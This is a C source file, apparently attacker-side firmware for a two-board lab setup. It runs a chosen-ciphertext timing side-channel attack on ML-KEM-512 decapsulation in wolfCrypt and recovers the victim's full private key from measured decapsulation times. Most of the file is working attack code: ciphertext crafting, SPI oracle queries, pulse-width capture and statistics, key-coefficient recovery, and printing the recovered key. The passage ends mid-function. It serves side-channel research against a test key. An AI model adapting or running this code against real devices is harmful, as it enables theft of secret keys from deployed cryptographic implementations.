/* attacker.c -- two-board ML-KEM timing attack, ATTACKER side (NUCLEO-U5A5ZJ-Q, SPI master).
 *
 * Holds no key. Crafts chosen ML-KEM-512 ciphertexts (pure integer arithmetic, ported from the
 * single-board PoC poc.c part 6), sends them to the victim (NUCLEO-F207ZG) over SPI3, times the
 * victim's decapsulation, and recovers the victim's whole private key from timing alone.
 *
 * Two oracles per query (see ../README.md):
 *   mode A (exact): the victim returns the DWT cycle count it measured around its own decap.
 *   mode C (black-box): the victim pulses PF12 high around its decap; this board hardware-captures
 *                       both edges on TIM2_CH1 (PA0) and uses the pulse width as the oracle.
 *
 * SPI wiring (SPI3, CN7 pin-for-pin, both boards): SCK PB3, MISO PB4, MOSI PB5, NSS PA4 (software,
 * driven as GPIO by this master), GND. Trigger: victim PF12 -> this board PA0/TIM2_CH1 (CN10-29).
 *
 * NOTE: the register-level details (AF numbers, SPI slave timing on the victim) are written from the
 * board docs but are NOT hardware-verified here; bring-up order is PING -> mode A -> mode C.
 */
#include "main.h"
#include "app.h"
#include "kat_s0.h"     /* kat_s[512]: the true key of the fixed test victim, for verification only */
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <math.h>
#include <wolfssl/options.h>
#include <wolfssl/wolfcrypt/settings.h>
#include <wolfssl/wolfcrypt/wc_mlkem.h> /* poc_mlkem512_check_s(): real public-key validity check (mode k) */
#include "kat_pk0.h"    /* kat_pk[800]: the victim's PUBLIC key -- lets the attacker verify a recovered s */

/* ---- ML-KEM-512 / protocol constants ---- */
#define CTSZ   768                 /* WC_ML_KEM_512_CIPHER_TEXT_SIZE */
#define C1SZ   640                 /* WC_ML_KEM_512_POLY_VEC_COMPRESSED_SZ (c1 length) */
#define MLKEM_Q_  3329
#define MLKEM_QH_ 1664
#define CMD_PING  0x00
#define CMD_DECAP 0x01
#define CMD_PULSE 0x02             /* channel self-test: short PF12 pulse of k extra cycles */
#define CMD_PULSE_LONG 0x03        /* channel self-test: decap-length PF12 pulse + k extra cycles */
#define RESP_ACK  0xA5
#define NREPS     1                /* mode A: timing repeats per query (min). 1 is exact at 16 MHz
                                      (victim cycle-exact, jitter 0); raise if the victim is not. */

/* ---- mode C (black-box PF12-pulse oracle) tuning ---- */
#define NREPS_C         2          /* pulses accumulated per ciphertext (mean). With crystal clocks the
                                      channel self-test shows ~0.4-tick noise vs a ~20-tick/cycle signal
                                      (single-shot tens of sigma), so 1-2 suffices; raise for RC-clock noise. */
#define NREPS_C_ANCHOR  32         /* pulses per anchor (tighter estimate) */

/* ---- mode I (IRQ model: command-end -> data-ready edge) tuning ---- */
/* Mode I's START is now a HARDWARE TIM2 timestamp of the true end-of-transfer: the last command byte is
 * bit-banged (spi_send_decap_timed) and both the start and the done edge sit on TIM2, so the old
 * HAL-completion start jitter is gone and mode I resolves like mode C. These can be small; raise only if a
 * noisy clock needs it. */
#define NREPS_I         0          /* reps per ciphertext for mode I: 0 = auto-size from measured gap & jitter */
#define NREPS_I_ANCHOR  64         /* reps per anchor for mode I: the i0 self-search needs clean anchors */
#define AUTO_NREPS_K    8          /* auto grid reps: n = (K*sd/gap)^2 ; K=8 ~ 4-sigma to the decision boundary */
#define TEST_NREPS      256        /* mode T: pulses per width point in the SHORT channel self-test */
#define TEST_NREPS_LONG 64         /* mode T: samples per point for the slow decap-length pulses */
#define TEST_KMAX       8          /* mode T: sweep pulse width 0..TEST_KMAX extra cycles */
#define NREPS_C_MAX     256        /* capture buffer size; must be >= NREPS_C, NREPS_C_ANCHOR, TEST_NREPS */
#define COEF_START      0          /* first coefficient index (0..511) to recover in mode C */
#define COEF_COUNT      512        /* number of coefficients to recover in mode C (<= 512) */
/* ---- mode k (adaptive: escalate reps until the wolfCrypt public-key check passes) ---- */
#define ADAPT_STEP      1          /* reps added per round (1 = exact minimum, zero overshoot) */
#define ADAPT_CAP       512        /* safety cap on cumulative reps/ciphertext (stop if never valid) */
/* Spin-wait cap for a PF12 edge in wait_trigger(); 0 = block forever (debug-friendly, no timeout). */
#define WAIT_TRIGGER_TIMEOUT  50000000u

/* ---- runtime-tunable copies of the knobs above (setup menu 's'): no rebuild, attacker-only, no victim
 *      or hardware change. The #defines are just the power-on defaults. ---- */
static int g_nreps_c         = NREPS_C;
static int g_nreps_c_anchor  = NREPS_C_ANCHOR;
static int g_nreps_i         = NREPS_I;
static int g_nreps_i_anchor  = NREPS_I_ANCHOR;
static int g_coef_start      = COEF_START;
static int g_coef_count      = COEF_COUNT;
static int g_test_nreps      = TEST_NREPS;
static int g_test_nreps_long = TEST_NREPS_LONG;
static int g_adapt_step      = ADAPT_STEP;    /* mode k: reps added per round */

/* ---- HAL handles ---- */
static SPI_HandleTypeDef hspi3;
static TIM_HandleTypeDef htim2;

/* ---- NSS (PA4) software chip-select, active low ---- */
#define NSS_PORT GPIOA
#define NSS_PIN  GPIO_PIN_4
static inline void nss_low(void)  { HAL_GPIO_WritePin(NSS_PORT, NSS_PIN, GPIO_PIN_RESET); }
static inline void nss_high(void) { HAL_GPIO_WritePin(NSS_PORT, NSS_PIN, GPIO_PIN_SET); }

/* ---- build identity: CRC32 over the whole device flash (simple, always valid) ----
 * Fingerprints the exact binary running. Unused flash reads 0xFF, so the value is reproducible when
 * the device is mass-erased before programming; any build change changes the CRC regardless.
 * Nibble-table CRC32 (poly 0xEDB88320) keeps the boot scan fast. */
#define FW_FLASH_SIZE (4096u * 1024u)   /* STM32U5A5ZJ: 4096 KB flash at 0x08000000 */
static void fw_print_build_id(const char *role)
{
  static const uint32_t t[16] = {
    0x00000000,0x1DB71064,0x3B6E20C8,0x26D930AC,0x76DC4190,0x6B6B51F4,0x4DB26158,0x5005713C,
    0xEDB88320,0xF00F9344,0xD6D6A3E8,0xCB61B38C,0x9B64C2B0,0x86D3D2D4,0xA00AE278,0xBDBDF21C };
  const uint8_t *flash = (const uint8_t *)0x08000000u;
  uint32_t crc = 0xFFFFFFFFu;
  for (uint32_t i = 0; i < FW_FLASH_SIZE; i++) {
    crc ^= flash[i];
    crc = (crc >> 4) ^ t[crc & 0xF];
    crc = (crc >> 4) ^ t[crc & 0xF];
  }
  crc = ~crc;
  printf("build-id: %s fw-crc32=0x%08lX flash=%luKB built=%s %s\r\n",
         role, (unsigned long)crc, (unsigned long)(FW_FLASH_SIZE / 1024u), __DATE__, __TIME__);
}

/* ======================================================================= */
/* Peripheral init                                                          */
/* ======================================================================= */
void HAL_SPI_MspInit(SPI_HandleTypeDef *hspi)
{
  if (hspi->Instance != SPI3) return;
  GPIO_InitTypeDef g = {0};
  __HAL_RCC_SPI3_CLK_ENABLE();
  __HAL_RCC_GPIOB_CLK_ENABLE();
  __HAL_RCC_GPIOA_CLK_ENABLE();
  /* PB3=SCK, PB4=MISO, PB5=MOSI on AF6 (SPI3) */
  g.Pin = GPIO_PIN_3 | GPIO_PIN_4 | GPIO_PIN_5;
  g.Mode = GPIO_MODE_AF_PP;
  g.Pull = GPIO_NOPULL;
  g.Speed = GPIO_SPEED_FREQ_VERY_HIGH;
  g.Alternate = GPIO_AF6_SPI3;
  HAL_GPIO_Init(GPIOB, &g);
  /* PA4 = NSS as plain GPIO output (software CS), idle high */
  g.Pin = NSS_PIN;
  g.Mode = GPIO_MODE_OUTPUT_PP;
  g.Pull = GPIO_NOPULL;
  g.Alternate = 0;
  HAL_GPIO_Init(NSS_PORT, &g);
  HAL_GPIO_WritePin(NSS_PORT, NSS_PIN, GPIO_PIN_SET);
}

void HAL_TIM_IC_MspInit(TIM_HandleTypeDef *htim)
{
  if (htim->Instance != TIM2) return;
  GPIO_InitTypeDef g = {0};
  __HAL_RCC_TIM2_CLK_ENABLE();
  __HAL_RCC_GPIOA_CLK_ENABLE();
  /* PA0 = TIM2_CH1 on AF1 (trigger input from victim PF12) */
  g.Pin = GPIO_PIN_0;
  g.Mode = GPIO_MODE_AF_PP;
  g.Pull = GPIO_PULLDOWN;             /* idle low; victim drives high during decap */
  g.Speed = GPIO_SPEED_FREQ_VERY_HIGH;
  g.Alternate = GPIO_AF1_TIM2;
  HAL_GPIO_Init(GPIOA, &g);
}

static void spi3_master_init(void)
{
  hspi3.Instance = SPI3;
  hspi3.Init.Mode = SPI_MODE_MASTER;
  hspi3.Init.Direction = SPI_DIRECTION_2LINES;
  hspi3.Init.DataSize = SPI_DATASIZE_8BIT;
  hspi3.Init.CLKPolarity = SPI_POLARITY_LOW;      /* mode 0 */
  hspi3.Init.CLKPhase = SPI_PHASE_1EDGE;
  hspi3.Init.NSS = SPI_NSS_SOFT;                  /* NSS driven as GPIO (PA4) */
  hspi3.Init.BaudRatePrescaler = SPI_BAUDRATEPRESCALER_32;  /* 160/32 = 5 MHz; victim slave is >=16 MHz
                                                              (SCK <= fPCLK/2), so 5 MHz is within margin */
  hspi3.Init.FirstBit = SPI_FIRSTBIT_MSB;
  hspi3.Init.TIMode = SPI_TIMODE_DISABLE;
  hspi3.Init.CRCCalculation = SPI_CRCCALCULATION_DISABLE;
  hspi3.Init.CRCPolynomial = 7;
  hspi3.Init.NSSPMode = SPI_NSS_PULSE_DISABLE;
  hspi3.Init.NSSPolarity = SPI_NSS_POLARITY_LOW;
  hspi3.Init.FifoThreshold = SPI_FIFO_THRESHOLD_01DATA;
  hspi3.Init.MasterSSIdleness = SPI_MASTER_SS_IDLENESS_00CYCLE;
  hspi3.Init.MasterInterDataIdleness = SPI_MASTER_INTERDATA_IDLENESS_00CYCLE;
  hspi3.Init.MasterReceiverAutoSusp = SPI_MASTER_RX_AUTOSUSP_DISABLE;
  hspi3.Init.MasterKeepIOState = SPI_MASTER_KEEP_IO_STATE_DISABLE;
  hspi3.Init.IOSwap = SPI_IO_SWAP_DISABLE;
  if (HAL_SPI_Init(&hspi3) != HAL_OK) Error_Handler();
}

/* TIM2 (32-bit) free-running at the timer clock; CH1 input-capture on BOTH edges of PA0. */
static void tim2_ic_init(void)
{
  TIM_IC_InitTypeDef ic = {0};
  htim2.Instance = TIM2;
  htim2.Init.Prescaler = 0;                        /* count at full timer clock (~160 MHz) */
  htim2.Init.CounterMode = TIM_COUNTERMODE_UP;
  htim2.Init.Period = 0xFFFFFFFFu;                 /* 32-bit free-run */
  htim2.Init.ClockDivision = TIM_CLOCKDIVISION_DIV1;
  htim2.Init.AutoReloadPreload = TIM_AUTORELOAD_PRELOAD_DISABLE;
  if (HAL_TIM_IC_Init(&htim2) != HAL_OK) Error_Handler();

  ic.ICPolarity = TIM_INPUTCHANNELPOLARITY_BOTHEDGE;
  ic.ICSelection = TIM_ICSELECTION_DIRECTTI;
  ic.ICPrescaler = TIM_ICPSC_DIV1;
  ic.ICFilter = 0;
  if (HAL_TIM_IC_ConfigChannel(&htim2, &ic, TIM_CHANNEL_1) != HAL_OK) Error_Handler();
  if (HAL_TIM_IC_Start(&htim2, TIM_CHANNEL_1) != HAL_OK) Error_Handler();
}

/* ======================================================================= */
/* Chosen-ciphertext crafting (pure integer, from poc.c)                    */
/* ======================================================================= */
static int dec10(int d){ return (((d & 0x3ff) * MLKEM_Q_) + 512) >> 10; }
static int dec4 (int e){ return (((e & 0xf ) * MLKEM_Q_) + 8  ) >> 4;  }
static int msgbit(int w){ w = ((w % MLKEM_Q_) + MLKEM_Q_) % MLKEM_Q_; return ((((w) << 1) + MLKEM_QH_) / MLKEM_Q_) & 1; }

/* craft u = codeword d at (poly p, coeff t); v = codeword e at coeff i0. */
static void craft_u(uint8_t *ct, int p, int t, int d, int i0, int e)
{
  memset(ct, 0, CTSZ);
  int base = p * 320, g = t / 4, l = t % 4;
  uint64_t val = (uint64_t)(d & 0x3ff) << (10 * l);
  for (int b = 0; b < 5; b++) ct[base + g * 5 + b] = (uint8_t)(val >> (8 * b));
  uint8_t *c2 = ct + C1SZ;
  if (i0 & 1) c2[i0 >> 1] = (uint8_t)((e & 0xf) << 4);
  else        c2[i0 >> 1] = (uint8_t)(e & 0xf);
}

/* ======================================================================= */
/* SPI protocol + timing                                                    */
/* ======================================================================= */
static uint8_t  g_cmdbuf[1 + CTSZ];
static uint8_t  g_dummy[1 + CTSZ];     /* throwaway RX during command */
static uint8_t  g_resp[8];

/* Send one command frame [cmd][payload...]; master clocks, ignores MISO. */
static int spi_send(uint8_t cmd, const uint8_t *payload, uint32_t plen)
{
  g_cmdbuf[0] = cmd;
  if (plen) memcpy(g_cmdbuf + 1, payload, plen);
  nss_low();
  HAL_StatusTypeDef s = HAL_SPI_TransmitReceive(&hspi3, g_cmdbuf, g_dummy, (uint16_t)(1 + plen), 1000);
  nss_high();
  return (s == HAL_OK) ? 0 : -1;
}

/* Read a fixed-size response by clocking out dummy bytes (victim drives MISO). */
static int spi_read(uint8_t *resp, uint32_t n)
{
  memset(g_dummy, 0, n);
  nss_low();
  HAL_StatusTypeDef s = HAL_SPI_TransmitReceive(&hspi3, g_dummy, resp, (uint16_t)n, 1000);
  nss_high();
  return (s == HAL_OK) ? 0 : -1;
}

/* Wait for the victim's PF12 pulse on TIM2_CH1; return the pulse width in timer ticks (mode C).
 * Returns 0 and *ok=0 on timeout. */
static uint32_t wait_trigger(int *ok)
{
  volatile uint32_t spins;
  uint32_t t_start = 0, t_end = 0;
  /* NB: the CC1 flag was cleared in query() BEFORE the command was sent, so the victim's rising edge
     (emitted only after it has received the full command) cannot be lost to a clear-vs-edge race. */
  /* rising edge = decap start */
  for (spins = 0; WAIT_TRIGGER_TIMEOUT == 0u || spins < WAIT_TRIGGER_TIMEOUT; spins++)
    if (__HAL_TIM_GET_FLAG(&htim2, TIM_FLAG_CC1)) { t_start = HAL_TIM_ReadCapturedValue(&htim2, TIM_CHANNEL_1); __HAL_TIM_CLEAR_FLAG(&htim2, TIM_FLAG_CC1); break; }
  if (WAIT_TRIGGER_TIMEOUT != 0u && spins >= WAIT_TRIGGER_TIMEOUT) { *ok = 0; return 0; }
  /* falling edge = decap end */
  for (spins = 0; WAIT_TRIGGER_TIMEOUT == 0u || spins < WAIT_TRIGGER_TIMEOUT; spins++)
    if (__HAL_TIM_GET_FLAG(&htim2, TIM_FLAG_CC1)) { t_end = HAL_TIM_ReadCapturedValue(&htim2, TIM_CHANNEL_1); __HAL_TIM_CLEAR_FLAG(&htim2, TIM_FLAG_CC1); break; }
  if (WAIT_TRIGGER_TIMEOUT != 0u && spins >= WAIT_TRIGGER_TIMEOUT) { *ok = 0; return 0; }
  *ok = 1;
  return t_end - t_start;                          /* 32-bit, no wrap over a ~10ms pulse */
}

/* One oracle query, NREPS times; returns median mode-C ticks (durC) and min mode-A count (countA). */
static void query(const uint8_t *ct, uint32_t *countA, uint32_t *durC)
{
  uint32_t cA[NREPS], dC[NREPS];
  for (int r = 0; r < NREPS; r++) {
    __HAL_TIM_CLEAR_FLAG(&htim2, TIM_FLAG_CC1);    /* clear stale capture BEFORE the victim can pulse */
    spi_send(CMD_DECAP, ct, CTSZ);
    int ok = 0;
    dC[r] = wait_trigger(&ok);                     /* mode C: TIM2 pulse width */
    /* small settle so the victim has loaded its response before we clock it out */
    for (volatile int w = 0; w < 2000; w++) { __NOP(); }
    spi_read(g_resp, 5);                           /* [ACK][count LE 4] */
    cA[r] = (g_resp[0] == RESP_ACK)
          ? ((uint32_t)g_resp[1] | ((uint32_t)g_resp[2] << 8) | ((uint32_t)g_resp[3] << 16) | ((uint32_t)g_resp[4] << 24))
          : 0xFFFFFFFFu;
    if (!ok) dC[r] = 0xFFFFFFFFu;
  }
  /* mode A: min (exact, deterministic). mode C: median (robust to jitter). */
  uint32_t mnA = 0xFFFFFFFFu;
  for (int r = 0; r < NREPS; r++) if (cA[r] < mnA) mnA = cA[r];
  /* insertion sort dC, take median */
  for (int i = 1; i < NREPS; i++){ uint32_t k = dC[i]; int j = i-1; while(j>=0 && dC[j]>k){ dC[j+1]=dC[j]; j--; } dC[j+1]=k; }
  *countA = mnA;
  *durC = dC[NREPS / 2];
}

/* ======================================================================= */
/* Full-key recovery (part 6 of poc.c), run over the SPI oracle             */
/* ======================================================================= */
static const int ELEVELS[] = {3, 4, 5};
#define NE 3
static const int DVALS[] = {0, 24, 48, 72};
#define ND 4

/* Recover the key using one oracle column (countA for mode A, durC for mode C). `useC` selects it.
 * Returns #correct against kat_s[]. */
static int recover(int useC, int fixed_i0, int *found_i0)
{
  static uint8_t ct[CTSZ];
  static signed char rec[512];
  uint32_t cA, dC;

  /* Anchors: m0 = all-zero message, m1 = e_i0. */
  craft_u(ct, 0, 0, 0, 1, 2);                      /* d=0 -> u=0, v_1=416 (bit0) -> m0 */
  query(ct, &cA, &dC); uint32_t T0 = useC ? dC : cA;
  int i0 = -1; uint32_t T1 = 0;
  if (fixed_i0 > 0) {                              /* reuse the message bit mode A already found */
    i0 = fixed_i0;
    craft_u(ct, 0, 0, 0, i0, 5);
    query(ct, &cA, &dC); T1 = useC ? dC : cA;
  } else {                                         /* search for a message bit the oracle separates */
    for (int i = 1; i < 64; i++) {
      craft_u(ct, 0, 0, 0, i, 5);                  /* d=0, v_i=1040 (bit1) -> m1=e_i */
      query(ct, &cA, &dC); uint32_t t = useC ? dC : cA;
      if (t != T0) { i0 = i; T1 = t; break; }
    }
  }
  if (found_i0) *found_i0 = i0;
  if (i0 < 0) { printf("  [%s] no separating message bit found\r\n", useC ? "C" : "A"); return -1; }
  printf("  [%s] i0=%d anchors T0=%lu T1=%lu (gap %ld)\r\n",
         useC ? "C" : "A", i0, (unsigned long)T0, (unsigned long)T1, (long)T1 - (long)T0);

  int correct = 0;
  for (int p = 0; p < 2; p++) for (int j = 0; j < 256; j++) {
    int t = (((i0 - j) % 256) + 256) % 256;
    int sign = (j <= i0) ? 1 : -1;
    int score[7] = {0};
    for (int ei = 0; ei < NE; ei++) for (int di = 0; di < ND; di++) {
      int d = DVALS[di], e = ELEVELS[ei];
      craft_u(ct, p, t, d, i0, e);
      query(ct, &cA, &dC);
      uint32_t tm = useC ? dC : cA;
      uint32_t a0 = (tm > T0) ? tm - T0 : T0 - tm;
      uint32_t a1 = (tm > T1) ? tm - T1 : T1 - tm;
      int bit = (a1 < a0) ? 1 : 0;                 /* nearest anchor */
      for (int s = -3; s <= 3; s++) if (msgbit(dec4(e) - sign * dec10(d) * s) == bit) score[s + 3]++;
    }
    int ro = -3; for (int s = -3; s <= 3; s++) if (score[s + 3] > score[ro + 3]) ro = s;
    rec[p * 256 + j] = (signed char)ro;
    if (ro == kat_s[p * 256 + j]) correct++;
  }
  printf("  [%s] recovered %d/512 coefficients correctly\r\n", useC ? "C" : "A", correct);
  if (!useC) {   /* dump the key once (mode A is the authoritative recovery) */
    printf("  recovered s = s[0]||s[1]:");
    for (int i = 0; i < 512; i++) { if (i % 32 == 0) printf("\r\n    "); printf("%d ", rec[i]); }
    printf("\r\n");
  }
  return correct;
}

/* ======================================================================= */
/* Mode C: accumulated-mean oracle + least-squares recovery                 */
/* ======================================================================= */
/* Print a tick value as integer.hundredths without relying on %f (nano printf may omit float). */
static void print_ticks(const char *pre, double x, const char *post)
{
  long h = (long)(x * 100.0 + (x >= 0.0 ? 0.5 : -0.5));   /* round to hundredths */
  long whole = h / 100;
  long frac  = h % 100; if (frac < 0) frac = -frac;
  printf("%s%ld.%02ld%s", pre, whole, frac, post);
}

/* Measure the victim's PF12 pulse width `nreps` times for one ciphertext; return the mean in ticks.
 * One decap per request (victim untouched): the deterministic per-decap leak accumulates while the
 * asynchronous 160/16 MHz capture dithers the quantization, so the mean resolves it. We still clock
 * out the 5-byte response each time so the victim's blocking spi_tx unblocks (protocol lockstep).
 * Returns -1.0 if no pulse was captured. */
static double mean_sd_of(const uint32_t *buf, int n, double *sd_out)
{
  if (n == 0) { if (sd_out) *sd_out = -1.0; return -1.0; }
  uint64_t sum = 0;
  for (int i = 0; i < n; i++) sum += buf[i];
  double mean = (double)sum / (double)n;
  if (sd_out) {
    double var = 0.0;
    for (int i = 0; i < n; i++) { double e = (double)buf[i] - mean; var += e * e; }
    *sd_out = sqrt(var / ((n > 1) ? (double)(n - 1) : 1.0));
  }
  return mean;
}

static double measure_C_mean(const uint8_t *ct, int nreps, double *sd_out)
{
  static uint32_t buf[NREPS_C_MAX];
  if (nreps > NREPS_C_MAX) nreps = NREPS_C_MAX;
  int n = 0;
  for (int r = 0; r < nreps; r++) {
    __HAL_TIM_CLEAR_FLAG(&htim2, TIM_FLAG_CC1);          /* clear stale capture before the victim pulses */
    spi_send(CMD_DECAP, ct, CTSZ);
    int ok = 0;
    uint32_t d = wait_trigger(&ok);                      /* TIM2 pulse width (ticks) */
    for (volatile int w = 0; w < 2000; w++) { __NOP(); } /* settle before clocking the response */
    spi_read(g_resp, 5);                                 /* drain [ACK][count LE4] */
    if (ok) buf[n++] = d;
  }
  return mean_sd_of(buf, n, sd_out);
}

/* Wait for the victim's PF12 pulse and return the absolute TIM2 capture of its FALLING edge (decap-done /
 * data-ready). Consumes the rising edge (decap-start) first. Returns 0 and *ok=0 on timeout. */
static uint32_t wait_done(int *ok)
{
  volatile uint32_t spins;
  uint32_t t_fall = 0;
  for (spins = 0; WAIT_TRIGGER_TIMEOUT == 0u || spins < WAIT_TRIGGER_TIMEOUT; spins++)    /* rising: start */
    if (__HAL_TIM_GET_FLAG(&htim2, TIM_FLAG_CC1)) { (void)HAL_TIM_ReadCapturedValue(&htim2, TIM_CHANNEL_1); __HAL_TIM_CLEAR_FLAG(&htim2, TIM_FLAG_CC1); break; }
  if (WAIT_TRIGGER_TIMEOUT != 0u && spins >= WAIT_TRIGGER_TIMEOUT) { *ok = 0; return 0; }
  for (spins = 0; WAIT_TRIGGER_TIMEOUT == 0u || spins < WAIT_TRIGGER_TIMEOUT; spins++)    /* falling: done */
    if (__HAL_TIM_GET_FLAG(&htim2, TIM_FLAG_CC1)) { t_fall = HAL_TIM_ReadCapturedValue(&htim2, TIM_CHANNEL_1); __HAL_TIM_CLEAR_FLAG(&htim2, TIM_FLAG_CC1); break; }
  if (WAIT_TRIGGER_TIMEOUT != 0u && spins >= WAIT_TRIGGER_TIMEOUT) { *ok = 0; return 0; }
  *ok = 1;
  return t_fall;
}

/* Bit-bang one byte on PB3=SCK / PB5=MOSI (SPI mode 0, MSB first), then return the TIM2 timestamp of the
 * end of that byte. Used to drive the LAST command byte by hand so we hardware-timestamp the exact
 * end-of-transfer (= the victim's last-bit-received instant), free of HAL-completion jitter. PB3/PB5 flip
 * MODER->output for the byte and back to AF (SPI) afterwards; AFRL already holds AF6 from the SPI MspInit.
 * The per-bit MOSI write MUST be data-independent: `byte` is the last ciphertext byte and differs per grid
 * ciphertext, so a branch here would shift the timestamp by the bit pattern (~1-3 cyc/bit, up to tens of
 * ticks) -- biasing cstart per ct and swamping the ~7-15-tick leak. So it is branchless; the timestamp is
 * then a fixed code point after the last edge, the same for every byte value. */
static uint32_t bitbang_last_byte(uint8_t byte)
{
  GPIOB->BSRR = (1u << (3 + 16)) | (1u << (5 + 16));                /* SCK=0, MOSI=0 (idle, mode 0) */
  uint32_t moder = GPIOB->MODER;
  GPIOB->MODER = (moder & ~((3u << 6) | (3u << 10))) | (1u << 6) | (1u << 10);  /* PB3,PB5 -> GPIO output */
  for (int b = 7; b >= 0; b--) {
    uint32_t m = 0u - ((uint32_t)(byte >> b) & 1u);               /* all-ones if bit set, else 0 */
    GPIOB->BSRR = ((1u << 5) & m) | ((1u << (5 + 16)) & ~m);       /* MOSI: branchless -> byte-independent timing */
    for (volatile int d = 0; d < 8; d++) { __NOP(); }              /* setup (~2 MHz SCK: safe for the slave) */
    GPIOB->BSRR = (1u << 3);                                       /* SCK rising: victim samples this bit */
    for (volatile int d = 0; d < 8; d++) { __NOP(); }
    GPIOB->BSRR = (1u << (3 + 16));                                /* SCK falling */
    for (volatile int d = 0; d < 8; d++) { __NOP(); }
  }
  uint32_t t = __HAL_TIM_GET_COUNTER(&htim2);                      /* end-of-transfer timestamp (fixed point) */
  GPIOB->MODER = (moder & ~((3u << 6) | (3u << 10))) | (2u << 6) | (2u << 10);  /* PB3,PB5 -> AF6 (SPI) */
  return t;
}

/* Forward decl: the plain-HAL command-end variant (defined in the mode-j block) that mode I actually uses. */
static void spi_send_decap_timed_hal(const uint8_t *ct, uint32_t *cstart);

/* Send CMD_DECAP + 768-byte ct; the first 768 bytes go through the SPI engine, the LAST byte is bit-banged so
 * *cstart is the hardware TIM2 timestamp of the last SCK edge. It gives a very low-jitter timestamp BUT it is
 * ciphertext-dependent by ~8 ticks (proven in mode j) -- so mode I no longer uses it; it is kept only for the
 * mode-j bit-bang-vs-HAL comparison. NSS stays low across both phases. */
static void spi_send_decap_timed(const uint8_t *ct, uint32_t *cstart)
{
  g_cmdbuf[0] = CMD_DECAP;
  memcpy(g_cmdbuf + 1, ct, CTSZ);
  nss_low();
  HAL_SPI_TransmitReceive(&hspi3, g_cmdbuf, g_dummy, 768, 1000);   /* cmd + ct[0..766] (768 bytes) */
  *cstart = bitbang_last_byte(g_cmdbuf[768]);                      /* ct[767]: hand-clocked + timestamped */
  nss_high();
}

/* Mode I (IRQ model): latency from the attacker's end-of-SPI-command to the victim's data-ready edge.
 * Start = cstart, a software TIM2 read right after the (whole-command) blocking SPI transfer returns; stop =
 * the victim's done edge (PF12 falling, hardware-captured) -- the trigger used as a one-edge data-ready IRQ.
 * The command-end reference MUST be ciphertext-independent: an earlier bit-bang-the-last-byte scheme gave a
 * cleaner-looking timestamp but was ct-dependent by ~8 ticks (mode j), which corrupts recovery. The HAL read
 * carries no ct-bias; its only noise is the victim's RXNE-poll jitter (~16-20 ticks, random), so mode I needs
 * much more averaging than mode C (NREPS_I >> NREPS_C). Returns mean ticks, or -1.0 on failure. */
static double measure_I_mean(const uint8_t *ct, int nreps, double *sd_out)
{
  static uint32_t buf[NREPS_C_MAX];
  if (nreps > NREPS_C_MAX) nreps = NREPS_C_MAX;
  int n = 0;
  for (int r = 0; r < nreps; r++) {
    __HAL_TIM_CLEAR_FLAG(&htim2, TIM_FLAG_CC1);          /* clear stale capture before the victim pulses */
    uint32_t cstart;
    spi_send_decap_timed_hal(ct, &cstart);               /* whole command via SPI engine -> sw end-of-cmd stamp */
    int ok = 0;
    uint32_t done = wait_done(&ok);                      /* absolute TIM2 capture of the data-ready edge */
    for (volatile int w = 0; w < 2000; w++) { __NOP(); } /* settle before clocking the response */
    spi_read(g_resp, 5);                                 /* drain [ACK][count LE4] */
    if (ok) buf[n++] = done - cstart;                    /* latency (uint32 wrap-safe) */
  }
  return mean_sd_of(buf, n, sd_out);
}

/* ======================================================================= */
/* Mode j: mode-I channel self-test (jitter / ct-bias, no key recovery)      */
/* ======================================================================= */
/* Capture BOTH the rising (decap-start) and falling (decap-done) PF12 edges as absolute TIM2 ticks.
 * Like wait_done() but keeps the rising value too. Returns 0 on timeout. */
static int wait_edges(uint32_t *t_rise, uint32_t *t_fall)
{
  volatile uint32_t spins;
  uint32_t r = 0, f = 0;
  for (spins = 0; WAIT_TRIGGER_TIMEOUT == 0u || spins < WAIT_TRIGGER_TIMEOUT; spins++)
    if (__HAL_TIM_GET_FLAG(&htim2, TIM_FLAG_CC1)) { r = HAL_TIM_ReadCapturedValue(&htim2, TIM_CHANNEL_1); __HAL_TIM_CLEAR_FLAG(&htim2, TIM_FLAG_CC1); break; }
  if (WAIT_TRIGGER_TIMEOUT != 0u && spins >= WAIT_TRIGGER_TIMEOUT) return 0;
  for (spins = 0; WAIT_TRIGGER_TIMEOUT == 0u || spins < WAIT_TRIGGER_TIMEOUT; spins++)
    if (__HAL_TIM_GET_FLAG(&htim2, TIM_FLAG_CC1)) { f = HAL_TIM_ReadCapturedValue(&htim2, TIM_CHANNEL_1); __HAL_TIM_CLEAR_FLAG(&htim2, TIM_FLAG_CC1); break; }
  if (WAIT_TRIGGER_TIMEOUT != 0u && spins >= WAIT_TRIGGER_TIMEOUT) return 0;
  *t_rise = r; *t_fall = f;
  return 1;
}

/* Send CMD_DECAP + the WHOLE ciphertext through the SPI engine (no bit-bang); *cstart = software TIM2 read
 * right after the blocking transfer returns. The "simple" command-end reference -- carries HAL-return jitter
 * but never hand-clocks data, so it cannot corrupt the last ciphertext byte. For the mode-j comparison. */
static void spi_send_decap_timed_hal(const uint8_t *ct, uint32_t *cstart)
{
  g_cmdbuf[0] = CMD_DECAP;
  memcpy(g_cmdbuf + 1, ct, CTSZ);
  nss_low();
  HAL_SPI_TransmitReceive(&hspi3, g_cmdbuf, g_dummy, (uint16_t)(1 + CTSZ), 1000);
  *cstart = __HAL_TIM_GET_COUNTER(&htim2);
  nss_high();
}

typedef struct { double mean, sd; uint32_t mn, mx; } stat_t;

static stat_t stat_of(const uint32_t *a, int n)
{
  stat_t s; uint64_t sum = 0; s.mn = 0xFFFFFFFFu; s.mx = 0; s.mean = 0; s.sd = 0;
  if (n <= 0) { s.mn = 0; return s; }
  for (int i = 0; i < n; i++) { sum += a[i]; if (a[i] < s.mn) s.mn = a[i]; if (a[i] > s.mx) s.mx = a[i]; }
  s.mean = (double)sum / (double)n;
  double v = 0; for (int i = 0; i < n; i++) { double e = (double)a[i] - s.mean; v += e * e; }
  s.sd = sqrt(v / ((n > 1) ? (double)(n - 1) : 1.0));
  return s;
}

static void print_stat(const char *label, const stat_t *s)
{
  printf("    %-18s", label);
  print_ticks("mean=", s->mean, "");
  print_ticks(" sd=", s->sd, "");
  printf(" span=%lu\r\n", (unsigned long)(s->mx - s->mn));
}

/* Run `nreps` decaps of ONE fixed ciphertext and collect width/handoff/latency stats. `use_bb` selects the
 * bit-bang command-end timestamp (mode I's current path) or the plain-HAL one. width is victim-only, so it
 * is the same in both passes; handoff = rise-cstart isolates the command-end reference. */
static void jitter_run(const uint8_t *ct, int nreps, int use_bb, stat_t *w, stat_t *h, stat_t *l)
{
